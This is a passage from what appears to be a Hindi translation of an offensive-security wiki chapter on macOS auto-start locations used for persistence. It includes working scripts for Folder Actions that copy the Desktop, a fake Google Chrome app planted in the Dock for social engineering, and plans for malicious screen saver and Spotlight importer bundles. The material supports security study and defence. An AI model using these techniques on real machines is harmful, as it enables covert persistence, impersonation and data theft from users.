- **ट्रिगर:** Automator चलने पर उपलब्ध ऐक्शन बंडल लोड करता है, लेकिन किसी ऐक्शन का कार्य तब चलता है, जब उसका उपयोग करने वाला वर्कफ़्लो निष्पादित होता है। Quick Action तब चलता है, जब उपयोगकर्ता उसे Finder, Services या किसी अन्य प्रदर्शित मेनू से चुनता है। Folder Action वर्कफ़्लो तब चलता है, जब आइटम उसके **पहले से संलग्न** फ़ोल्डर में जोड़े जाते हैं, और Calendar Alarm वर्कफ़्लो अपने निर्धारित इवेंट समय पर चलता है। [Apple के वर्कफ़्लो प्रकार](https://support.apple.com/guide/automator/aut7cac58839/mac) इन इवेंट्स में अंतर बताते हैं। केवल ऐक्शन या वर्कफ़्लो लिख देने से कोई फ़ोल्डर संलग्न नहीं होता और न ही कोई कैलेंडर इवेंट शेड्यूल होता है।
- **निष्पादन की पहचान और अनुमतियाँ:** वर्कफ़्लो चलाने वाला खाता; Automator या उसे शुरू करने वाले ऐप को ऐक्शन लोड करना होगा, और मौजूदा कोड-साइनिंग या गोपनीयता जाँचों को इसकी अनुमति देनी होगी। किसी सक्रिय वर्कफ़्लो में पहले से संदर्भित, लिखने योग्य ऐक्शन बंडल का मामला, नया ऐक्शन इंस्टॉल करके उसके चुने जाने की प्रतीक्षा करने से अलग है।

macOS 26.5.2 वाले परीक्षण Mac पर उपयोगकर्ता की `Automator` और `Services` डायरेक्टरी मौजूद थीं; `/Library/Automator` मौजूद नहीं थी। कोई सक्रिय वर्कफ़्लो बनाया, संलग्न या निष्पादित नहीं किया गया। किसी विशेष लोड पथ की पुष्टि करने के लिए अस्थायी खाते और केवल मार्कर वाले ऐक्शन/वर्कफ़्लो का उपयोग करें। इस इवेंट स्रोत के बारे में अधिक जानकारी अलग [Folder Actions](#folder-actions) अनुभाग में दी गई है।

### <span class="translation-source-anchor" id="folder-actions"></span>फ़ोल्डर क्रियाएँ

विवरण: [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
विवरण: [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन Folder Actions कॉन्फ़िगर करने के लिए, आपको **`System Events`** से संपर्क करने हेतु आर्ग्युमेंट के साथ `osascript` कॉल कर पाना होगा।
- TCC बायपास: [🟠](https://emojipedia.org/large-orange-circle)
  - इसे Desktop, Documents और Downloads जैसी कुछ बुनियादी TCC अनुमतियाँ मिली हुई हैं।

#### <span class="translation-source-anchor" id="location-14"></span>स्थान

- **`/Library/Scripts/Folder Action Scripts`**
  - रूट आवश्यक है
  - **ट्रिगर**: निर्दिष्ट फ़ोल्डर तक पहुँच
- **`~/Library/Scripts/Folder Action Scripts`**
  - **ट्रिगर**: निर्दिष्ट फ़ोल्डर तक पहुँच

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>विवरण और दुरुपयोग

Folder Actions ऐसी स्क्रिप्ट हैं जो फ़ोल्डर में बदलाव होने पर अपने आप ट्रिगर होती हैं—जैसे आइटम जोड़ना या हटाना, या फ़ोल्डर विंडो खोलना या उसका आकार बदलना जैसी अन्य कार्रवाइयाँ। इन ऐक्शन्स का उपयोग विभिन्न कार्यों के लिए किया जा सकता है, और इन्हें Finder UI या टर्मिनल कमांड जैसे अलग-अलग तरीकों से ट्रिगर किया जा सकता है।<sup>[[17]](#references)[[18]](#references)</sup>

Folder Actions सेट अप करने के लिए आपके पास ये विकल्प हैं:

1. [Automator](https://support.apple.com/guide/automator/welcome/mac) के साथ Folder Action वर्कफ़्लो बनाना और उसे सेवा के रूप में इंस्टॉल करना।
2. किसी फ़ोल्डर के संदर्भ मेनू में Folder Actions Setup का उपयोग करके स्क्रिप्ट को मैन्युअल रूप से जोड़ना।
3. Folder Action को प्रोग्रामेटिक रूप से सेट अप करने के लिए `System Events.app` को Apple Event संदेश भेजने हेतु OSAScript का उपयोग करना।
   - यह तरीका सिस्टम में ऐक्शन एम्बेड करने के लिए विशेष रूप से उपयोगी है और कुछ हद तक स्थायित्व प्रदान करता है।

निम्नलिखित स्क्रिप्ट इसका उदाहरण है कि Folder Action से क्या निष्पादित किया जा सकता है:

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

ऊपर दी गई स्क्रिप्ट को Folder Actions के लिए उपयोग योग्य बनाने हेतु, इसे इस कमांड से कंपाइल करें:

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

स्क्रिप्ट कंपाइल होने के बाद, नीचे दी गई स्क्रिप्ट चलाकर Folder Actions सेट अप करें। यह स्क्रिप्ट Folder Actions को वैश्विक रूप से सक्षम करेगी और विशेष रूप से पहले कंपाइल की गई स्क्रिप्ट को Desktop फ़ोल्डर से जोड़ेगी।

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

सेटअप स्क्रिप्ट इस कमांड से चलाएँ:

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- GUI के ज़रिए इस स्थायित्व को लागू करने का तरीका यह है:

यह वह स्क्रिप्ट है जिसे निष्पादित किया जाएगा:

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

इसे इस कमांड से कंपाइल करें: `osacompile -l JavaScript -o folder.scpt source.js`

इसे यहाँ ले जाएँ:

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

फिर, `Folder Actions Setup` ऐप खोलें, **वह फ़ोल्डर चुनें जिस पर आप नज़र रखना चाहते हैं** और अपने मामले में **`folder.scpt`** चुनें (मेरे मामले में मैंने इसका नाम output2.scp रखा था):

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

अब, अगर आप उस फ़ोल्डर को **Finder** से खोलेंगे, तो आपकी स्क्रिप्ट निष्पादित हो जाएगी।

यह कॉन्फ़िगरेशन base64 फ़ॉर्मेट में **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** पर मौजूद **plist** में संग्रहीत था।

अब, आइए GUI तक पहुँच के बिना इस स्थायित्व को तैयार करने की कोशिश करें:

1. इसे `/tmp` में बैकअप करने के लिए **कॉपी करें `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** :
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. आपने अभी-अभी जो Folder Actions सेट किए हैं, उन्हें **हटाएँ** :

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

अब जबकि हमारे पास एक खाली परिवेश है

3. बैकअप फ़ाइल कॉपी करें: `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. इस कॉन्फ़िगरेशन को लोड करने के लिए Folder Actions Setup.app खोलें: `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> और यह मेरे लिए काम नहीं किया, लेकिन राइट-अप में दिए गए निर्देश ये हैं:(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Dock के शॉर्टकट

राइट-अप: [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन आपको सिस्टम के अंदर एक दुर्भावनापूर्ण ऐप्लिकेशन इंस्टॉल करना होगा
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>स्थान

- `~/Library/Preferences/com.apple.dock.plist`
  - **ट्रिगर**: जब उपयोगकर्ता डॉक के अंदर ऐप पर क्लिक करता है

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>विवरण और एक्सप्लॉइटेशन

डॉक में दिखाई देने वाले सभी ऐप्लिकेशन इस plist में निर्दिष्ट होते हैं: **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

सिर्फ़ इस तरीके से **ऐप्लिकेशन जोड़ना** संभव है:

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

कुछ **सोशल इंजीनियरिंग** का इस्तेमाल करके, आप डॉक में **उदाहरण के लिए Google Chrome का रूप धारण** कर सकते हैं और असल में अपनी स्क्रिप्ट चला सकते हैं:

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>इनपुट मेथड्स

- **लिखने का लक्ष्य:** कोड वाला इनपुट-मेथड ऐप बंडल, जो `~/Library/Input Methods/` (उपयोगकर्ता) या `/Library/Input Methods/` (प्रशासक) में इंस्टॉल किया गया हो। यह Apple की सादे टेक्स्ट वाली `.inputplugin` कीबोर्ड-मैपिंग फ़ाइलों से अलग है, क्योंकि वे अपने आप में मनमाना कोड पेलोड नहीं होतीं।
- **ट्रिगर:** उपयोगकर्ता **सिस्टम सेटिंग्ज़ → कीबोर्ड → टेक्स्ट इनपुट** में इनपुट स्रोत जोड़ता/सक्षम करता है और फिर उसे चुनता या इस्तेमाल करता है। सिर्फ़ डायरेक्टरी में कॉपी किया गया बंडल इस बात का प्रमाण नहीं है कि macOS उसे लॉन्च करेगा। [Apple की मौजूदा इनपुट सोर्स गाइड](https://support.apple.com/guide/mac-help/mchl84525d76/mac) में स्रोतों को सक्षम करने और उनके बीच स्विच करने का वर्णन है; [Apple के InputMethodKit दस्तावेज़](https://developer.apple.com/documentation/inputmethodkit) में कोड वाले इनपुट मेथड्स की जानकारी दी गई है।
- **निष्पादन की पहचान और सुरक्षा शर्तें:** यह मेथड साइन-इन किए हुए उपयोगकर्ता के रूप में चलता है, और इनपुट-मेथड पंजीकरण, कोड-साइनिंग तथा macOS के मौजूदा सुरक्षा जाँचों के अधीन है। मौजूदा सक्षम मेथड्स, जिनका एक्ज़ीक्यूटेबल लिखने योग्य हो, उनके लिए अलग पथ और हस्ताक्षर की समीक्षा आवश्यक है।

Apple के [तीसरे पक्ष के इनपुट मेथड पर पुराने नोट](https://developer.apple.com/library/archive/qa/qa1810/_index.html) में पहले ही चेतावनी दी गई थी कि कुछ पैलेट मेथड्स को इन डायरेक्टरी में कॉपी करने से वे Input Sources में दिखाई तक नहीं देते। macOS 26.5.2 वाले शोध Mac पर, उपयोगकर्ता की डायरेक्टरी मौजूद है, लेकिन कोई बंडल इंस्टॉल या सक्रिय नहीं किया गया था; इसलिए यह स्थानीय रनटाइम का परिणाम नहीं, बल्कि दस्तावेज़ित सशर्त पथ है।

### <span class="translation-source-anchor" id="color-pickers"></span>कलर पिकर्स

लेखन: [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - एक बहुत ही विशिष्ट कार्रवाई होनी ज़रूरी है
  - आप किसी दूसरे सैंडबॉक्स में पहुँच जाएँगे
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>स्थान

- `/Library/ColorPickers`
  - रूट आवश्यक
  - ट्रिगर: रंग चयनकर्ता का उपयोग करें
- `~/Library/ColorPickers`
  - ट्रिगर: रंग चयनकर्ता का उपयोग करें

#### <span class="translation-source-anchor" id="description--exploit"></span>विवरण और एक्सप्लॉइट

**रंग चयनकर्ता का बंडल** अपने कोड के साथ कंपाइल करें (उदाहरण के लिए आप [**इसका उपयोग कर सकते हैं**](https://github.com/viktorstrate/color-picker-plus)) और एक कंस्ट्रक्टर जोड़ें (जैसा कि [स्क्रीन सेवर अनुभाग](macos-auto-start-locations.md#screen-saver) में है) और बंडल को `~/Library/ColorPickers` में कॉपी करें।<sup>[[20]](#references)</sup>

फिर, रंग चयनकर्ता ट्रिगर होने पर आपका बंडल भी निष्पादित होना चाहिए।

यह इस बात पर निर्भर करता है कि कोई संगत ऐप सिस्टम रंग पैनल खोलता है और इंस्टॉल किए गए चयनकर्ता को चुनता है। [Apple की रंग-पैनल मार्गदर्शिका](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) पुराने बंडल स्थानों का वर्णन करती है। स्थानीय पथ की जाँच में पुरानी रंग-चयनकर्ता XPC सेवा मिली, लेकिन शोध Mac पर कोई चयनकर्ता इंस्टॉल या लोड नहीं था; केवल पथ के आधार पर TCC बायपास का निष्कर्ष न निकालें।

ध्यान दें कि आपकी लाइब्रेरी लोड करने वाले बाइनरी में **बहुत सख्त सैंडबॉक्स** है: `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### <span class="translation-source-anchor" id="finder-sync-plugins"></span>Finder Sync प्लगइन्स

**लेखन**: [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**लेखन**: [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: **नहीं, क्योंकि आपको अपना ऐप निष्पादित करना होगा**
- TCC बायपास: सक्षम एक्सटेंशन के सैंडबॉक्स और अनुमतियों पर निर्भर करता है; कोई सामान्य बायपास स्थापित नहीं है।

#### <span class="translation-source-anchor" id="location-17"></span>स्थान

- एक विशिष्ट ऐप

#### <span class="translation-source-anchor" id="description--exploit-1"></span>विवरण और एक्सप्लॉइट

Finder Sync Extension वाला एक ऐप उदाहरण [**यहाँ पाया जा सकता है**](https://github.com/D00MFist/InSync)।

ऐप्लिकेशन में `Finder Sync Extensions` हो सकते हैं। यह एक्सटेंशन उस ऐप के भीतर होगा जिसे निष्पादित किया जाएगा। इसके अलावा, एक्सटेंशन को अपना कोड निष्पादित करने के लिए किसी वैध Apple डेवलपर प्रमाणपत्र से **हस्ताक्षरित होना आवश्यक है** , इसे **सैंडबॉक्स में होना चाहिए** (हालाँकि इसमें कम सख्त अपवाद जोड़े जा सकते हैं) और इसे कुछ इस तरह से पंजीकृत करना होगा:<sup>[[21]](#references)[[22]](#references)</sup>

इंस्टॉल किए गए एक्सटेंशन को **सक्षम** भी होना चाहिए और Finder के किसी प्रासंगिक स्थान या आइटम के लिए सक्रिय किया जाना चाहिए; मनमाना `.appex` बंडल लिखना पर्याप्त नहीं है। [Apple का Finder Sync API](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) सक्षम स्थिति दिखाता है। नीचे दिए गए `pluginkit` कमांड स्पष्ट पंजीकरण और सक्षम करने का उदाहरण हैं, केवल फ़ाइल के आधार पर अपने-आप शुरू होने का नहीं। इस तरीके की दस्तावेज़ों के आधार पर समीक्षा की गई थी; शोध Mac पर कोई नया एक्सटेंशन इंस्टॉल या सक्षम नहीं किया गया।

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>स्क्रीन सेवर

विवरण: [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
विवरण: [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - लेकिन अंत में आप एक सामान्य ऐप्लिकेशन सैंडबॉक्स में होंगे
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-18"></span>स्थान

- `/System/Library/Screen Savers`
  - रूट आवश्यक
  - **ट्रिगर**: स्क्रीन सेवर चुनें
- `/Library/Screen Savers`
  - रूट आवश्यक
  - **ट्रिगर**: स्क्रीन सेवर चुनें
- `~/Library/Screen Savers`
  - **ट्रिगर**: स्क्रीन सेवर चुनें

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="description--exploit-2"></span>विवरण और एक्सप्लॉइट

Xcode में एक नया प्रोजेक्ट बनाएँ और नया **Screen Saver** बनाने के लिए टेम्पलेट चुनें। फिर, उसमें अपना कोड जोड़ें—उदाहरण के लिए, लॉग बनाने के लिए निम्नलिखित कोड।<sup>[[23]](#references)[[24]](#references)</sup>

इसे **बिल्ड** करें और `.saver` बंडल को **`~/Library/Screen Savers`** में कॉपी करें। फिर, Screen Saver GUI खोलें और उस पर क्लिक करें; इससे बहुत सारे लॉग बनने चाहिए:

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> ध्यान दें कि इस कोड को लोड करने वाली बाइनरी (`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`) की एंटाइटलमेंट में **`com.apple.security.app-sandbox`** मौजूद है, इसलिए आप **सामान्य ऐप्लिकेशन सैंडबॉक्स के भीतर** होंगे।

सेवर कोड:

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### <span class="translation-source-anchor" id="spotlight-plugins"></span>स्पॉटलाइट प्लगइन

विवरण: [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - लेकिन अंत में आप एक ऐप्लिकेशन सैंडबॉक्स में होंगे
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)
  - सैंडबॉक्स बहुत सीमित लगता है

#### <span class="translation-source-anchor" id="location-19"></span>स्थान

- `~/Library/Spotlight/`
  - **ट्रिगर**: Spotlight प्लगइन द्वारा प्रबंधित एक्सटेंशन वाली एक नई फ़ाइल बनाई जाती है।
- `/Library/Spotlight/`
  - **ट्रिगर**: Spotlight प्लगइन द्वारा प्रबंधित एक्सटेंशन वाली एक नई फ़ाइल बनाई जाती है।
  - रूट आवश्यक
- `/System/Library/Spotlight/`
  - **ट्रिगर**: Spotlight प्लगइन द्वारा प्रबंधित एक्सटेंशन वाली एक नई फ़ाइल बनाई जाती है।
  - रूट आवश्यक
- `Some.app/Contents/Library/Spotlight/`
  - **ट्रिगर**: Spotlight प्लगइन द्वारा प्रबंधित एक्सटेंशन वाली एक नई फ़ाइल बनाई जाती है।
  - नया ऐप आवश्यक

#### <span class="translation-source-anchor" id="description--exploitation-12"></span>विवरण और शोषण

Spotlight, macOS की अंतर्निहित खोज सुविधा है, जिसे उपयोगकर्ताओं को अपने कंप्यूटर पर मौजूद डेटा तक **तेज़ और व्यापक पहुँच** देने के लिए बनाया गया है।\
इस तेज़ खोज क्षमता को संभव बनाने के लिए, Spotlight एक **स्वामित्व वाला डेटाबेस** रखता है और **अधिकांश फ़ाइलों को पार्स** करके एक इंडेक्स बनाता है, जिससे फ़ाइल नामों और उनकी सामग्री—दोनों में तेज़ी से खोज की जा सकती है।<sup>[[25]](#references)</sup>

Spotlight की अंतर्निहित कार्यप्रणाली में 'mds' नाम की एक केंद्रीय प्रक्रिया शामिल है, जिसका अर्थ है **'मेटाडेटा सर्वर'।** यह प्रक्रिया पूरी Spotlight सेवा का संचालन करती है। इसके साथ कई 'mdworker' डेमन भी हैं, जो विभिन्न रखरखाव कार्य करते हैं, जैसे अलग-अलग फ़ाइल प्रकारों को इंडेक्स करना (`ps -ef | grep mdworker`)। ये कार्य Spotlight इम्पोर्टर प्लगइन्स, या **".mdimporter बंडलों**" के ज़रिए संभव होते हैं, जो Spotlight को विभिन्न फ़ाइल फ़ॉर्मैट की सामग्री समझने और इंडेक्स करने में सक्षम बनाते हैं।

प्लगइन्स या **`.mdimporter`** बंडल पहले बताए गए स्थानों पर मौजूद होते हैं। किसी नए बंडल को खोजा जाना और उसका किसी फ़ाइल प्रकार से मेल खाना ज़रूरी है; साथ ही, Spotlight को उस मेल खाती फ़ाइल को वास्तव में इंडेक्स करना चाहिए। केवल बंडल कॉपी करने से यह साबित नहीं होता कि वह लोड हो गया है। [Apple के MDImporter संदर्भ](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter) के अनुसार, लोडिंग किसी योग्य बदली हुई फ़ाइल से जुड़ी होती है। यहाँ macOS 26 पर Spotlight इम्पोर्टर के निष्पादन का परीक्षण नहीं किया गया।

चल रहे सभी **`mdimporters` को ढूँढ़ना** संभव है:

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

और, उदाहरण के लिए, **/Library/Spotlight/iBooksAuthor.mdimporter** का उपयोग इस प्रकार की फ़ाइलों को पार्स करने के लिए किया जाता है (अन्य के अलावा `.iba` और `.book` एक्सटेंशन वाली फ़ाइलें):

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
> यदि आप दूसरे `mdimporter` की Plist जाँचें, तो हो सकता है कि आपको **`UTTypeConformsTo`** प्रविष्टि न मिले। ऐसा इसलिए है क्योंकि वह एक अंतर्निहित _यूनिफ़ॉर्म टाइप आइडेंटिफ़ायर_ ([UTI](https://en.wikipedia.org/wiki/Uniform_Type_Identifier)) है और उसमें एक्सटेंशन निर्दिष्ट करने की आवश्यकता नहीं होती।
>
> इसके अलावा, सिस्टम के डिफ़ॉल्ट प्लगइन्स को हमेशा प्राथमिकता दी जाती है, इसलिए कोई हमलावर केवल उन फ़ाइलों तक पहुँच सकता है जिन्हें Apple के अपने `mdimporters` अन्यथा इंडेक्स नहीं करते।

अपना इम्पोर्टर बनाने के लिए आप इस प्रोजेक्ट से शुरुआत कर सकते हैं: [https://github.com/megrimm/pd-spotlight-importer](https://github.com/megrimm/pd-spotlight-importer) और फिर नाम बदलें, **`CFBundleDocumentTypes`** और **`UTImportedTypeDeclarations`** जोड़ें, ताकि यह उस एक्सटेंशन को सपोर्ट करे जिसे आप सपोर्ट करना चाहते हैं, और उन्हें **`schema.xml`** में दर्शाएँ।\
फिर, फ़ंक्शन **`GetMetadataForFile`** का कोड **बदलें** , ताकि प्रोसेस किए जाने वाले एक्सटेंशन वाली फ़ाइल बनने पर आपका पेलोड निष्पादित हो।

अंत में, अपना नया **`.mdimporter` बनाएँ और उसकी कॉपी** पहले बताए गए तीन स्थानों में से किसी एक पर रखें। आप **लॉग की निगरानी करके** या **`mdimport -L`** चलाकर जाँच सकते हैं कि यह लोड हुआ है या नहीं।

> [!TIP]
> हालाँकि इम्पोर्टर का सैंडबॉक्स बहुत प्रतिबंधात्मक है, `mdworker` फ़ाइलों को **विशेषाधिकार-युक्त रीड एक्सेस** के साथ इंडेक्स करता है। इसलिए एक दुर्भावनापूर्ण `.mdimporter`, TCC-संरक्षित स्थानों (Downloads, Pictures, Desktop, …) में मौजूद फ़ाइलों की *सामग्री* पढ़ सकता है और बिना किसी TCC प्रॉम्प्ट के उनसे निकाला गया मेटाडेटा बाहर भेज सकता है — यह **"Sploitlight" TCC बायपास (CVE-2025-31199)**, जिसे macOS Sequoia 15.4 में ठीक किया गया।<sup>[[55]](#references)</sup>

सिस्टम लॉग के बजाय **Darwin नोटिफ़िकेशन नामों** में संरक्षित बाइट्स ले जाने की macOS 26 की अलग तकनीक के बारे में, देखें [Darwin नोटिफ़िकेशन नामों के ज़रिए Spotlight इम्पोर्टर से डेटा का रिसाव](macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-bypasses/#spotlight-importer-leakage-via-darwin-notification-names)।<sup>[[57]](#references)</sup>

### <span class="translation-source-anchor" id="preference-pane"></span>~~प्रेफ़रेंस पेन~~

> [!CAUTION]
> ऐसा नहीं लगता कि यह अब काम कर रहा है।

विवरण: [https://theevilbit.github.io/beyond/beyond_0009/](https://theevilbit.github.io/beyond/beyond_0009/)<sup>[[26]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [🟠](https://emojipedia.org/large-orange-circle)
  - इसके लिए उपयोगकर्ता को एक विशिष्ट कार्रवाई करनी होगी
